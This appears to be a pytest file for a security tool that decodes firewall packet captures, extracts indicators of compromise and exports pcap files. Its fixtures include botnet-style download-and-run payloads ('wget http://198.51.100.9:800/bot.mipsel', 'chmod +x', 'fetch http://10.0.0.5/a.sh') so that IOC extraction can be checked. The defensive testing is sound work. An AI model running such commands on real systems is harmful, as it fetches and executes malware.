"""Packet captures from the SLS "Packet" column, decoded on the case detail."""
import base64
import struct

from conftest import upload
from fakelog import Event, inbound_exploit_with_packet, malware_dns, pan_packet, to_csv


def only_case(client):
    [case] = client.get("/api/cases", params={"tenant": "tenant-a"}).json()
    return case


def detail(client):
    return client.get(f"/api/cases/{only_case(client)['id']}").json()


def test_packet_is_decoded_into_layers_and_payload(client):
    upload(client, to_csv(inbound_exploit_with_packet(n=1)))
    [pkt] = detail(client)["packets"]
    assert pkt["ip"] == {"version": 4, "src": "203.0.113.50", "dst": "192.0.2.20", "ttl": 64, "protocol": "TCP"}
    assert pkt["transport"]["src_port"] == 41000
    assert pkt["transport"]["dst_port"] == 80
    assert pkt["transport"]["flags"] == ["PSH", "ACK"]
    assert "wget http://198.51.100.9:800/bot.mipsel" in pkt["payload_text"]
    assert pkt["captured_at"].startswith("2026-11-")


def test_iocs_are_extracted_from_the_payload(client):
    upload(client, to_csv(inbound_exploit_with_packet(n=1)))
    case = detail(client)
    iocs = {(i["type"], i["value"]) for i in case["packets"][0]["iocs"]}
    assert ("url", "http://198.51.100.9:800/bot.mipsel") in iocs
    assert ("ip", "198.51.100.9") in iocs
    assert ("command", "wget") in iocs and ("command", "chmod +x") in iocs
    # payload IOCs are also listed with the case IOCs
    assert ("url", "http://198.51.100.9:800/bot.mipsel") in [(i["type"], i["value"]) for i in case["iocs"]]


def test_http_request_fields_are_read(client):
    req = b"POST /cgi-bin/login.cgi HTTP/1.1\r\nHost: target.test\r\nUser-Agent: Hello-World\r\n\r\nuser=admin"
    upload(client, to_csv([Event(category="brute-force", threat="HTTP Brute Force", severity="High",
                                 subtype="vulnerability", action="reset-both",
                                 packet=pan_packet("10.1.0.60", "198.51.100.20", req))]))
    http = detail(client)["packets"][0]["http"]
    assert http == {"method": "POST", "path": "/cgi-bin/login.cgi", "host": "target.test", "user_agent": "Hello-World"}


def test_udp_packet_is_decoded(client):
    upload(client, to_csv([Event(category="dns-c2", threat="C2:beacon.test", severity="High",
                                 packet=pan_packet("10.1.0.70", "198.51.100.53", b"\x12\x34beacon",
                                                   proto="udp", sport=5353, dport=53))]))
    t = detail(client)["packets"][0]["transport"]
    assert (t["protocol"], t["src_port"], t["dst_port"]) == ("UDP", 5353, 53)


def test_unreadable_packet_is_reported_not_fatal(client):
    upload(client, to_csv([Event(category="info-leak", threat="Scan", packet="not base64 at all!!")]))
    [pkt] = detail(client)["packets"]
    assert pkt["error"]


def test_case_packets_download_as_pcap_for_wireshark(client):
    upload(client, to_csv(inbound_exploit_with_packet(n=2)))
    res = client.get(f"/api/cases/{only_case(client)['id']}/packets.pcap")
    assert res.status_code == 200
    assert res.headers["content-type"] == "application/vnd.tcpdump.pcap"
    body = res.content
    magic, _, _, _, _, _, linktype = struct.unpack("<IHHiIII", body[:24])
    assert (magic, linktype) == (0xA1B2C3D4, 1)
    _, _, incl, _ = struct.unpack("<IIII", body[24:40])
    second = 40 + incl
    assert len(body) > second + 16  # two records


def test_case_without_packets(client):
    upload(client, to_csv(malware_dns()))
    case = only_case(client)
    assert client.get(f"/api/cases/{case['id']}").json()["packets"] == []
    assert client.get(f"/api/cases/{case['id']}/packets.pcap").status_code == 404


def test_capture_with_unusual_link_header_still_decodes(client):

    raw = bytearray(base64.b64decode(pan_packet("203.0.113.7", "10.1.0.80", b"payload")))
    raw[48:50] = b"\x00\x08"  # link type field byte-swapped, as seen in some exports
    upload(client, to_csv([Event(category="brute-force", threat="SSH Brute Force", severity="High",
                                 packet=base64.b64encode(bytes(raw)).decode())]))
    [pkt] = detail(client)["packets"]
    assert pkt["ip"]["src"] == "203.0.113.7"
    assert pkt["payload_text"] == "payload"


def test_truncated_frame_is_reported_not_fatal(client):
    raw = base64.b64decode(pan_packet("203.0.113.7", "10.1.0.80", b"x"))[:36 + 16]  # cut inside the IP header
    upload(client, to_csv([Event(category="info-leak", threat="Scan", packet=base64.b64encode(raw).decode())]))
    res = client.get(f"/api/cases/{only_case(client)['id']}")
    assert res.status_code == 200
    assert res.json()["packets"][0]["error"]
    assert client.get("/api/overview", params={"tenant": "tenant-a"}).status_code == 200


def test_private_ip_in_url_is_not_a_domain_and_host_header_is_not_an_ioc(client):
    req = b"GET /x HTTP/1.1\r\nHost: target.test\r\n\r\nfetch http://10.0.0.5/a.sh"
    upload(client, to_csv([Event(category="code-execution", threat="Exploit", severity="High",
                                 packet=pan_packet("203.0.113.8", "192.0.2.40", req))]))
    iocs = {(i["type"], i["value"]) for i in detail(client)["packets"][0]["iocs"]}
    assert ("url", "http://10.0.0.5/a.sh") in iocs
    assert not any(v in ("10.0.0.5", "target.test") for t, v in iocs if t in ("domain", "ip"))


def test_base64_split_over_lines_still_decodes(client):
    b64 = pan_packet("203.0.113.9", "10.1.0.81", b"hello")
    upload(client, to_csv([Event(category="info-leak", threat="Scan", packet=b64[:40] + "\n" + b64[40:])]))
    assert detail(client)["packets"][0]["payload_text"] == "hello"
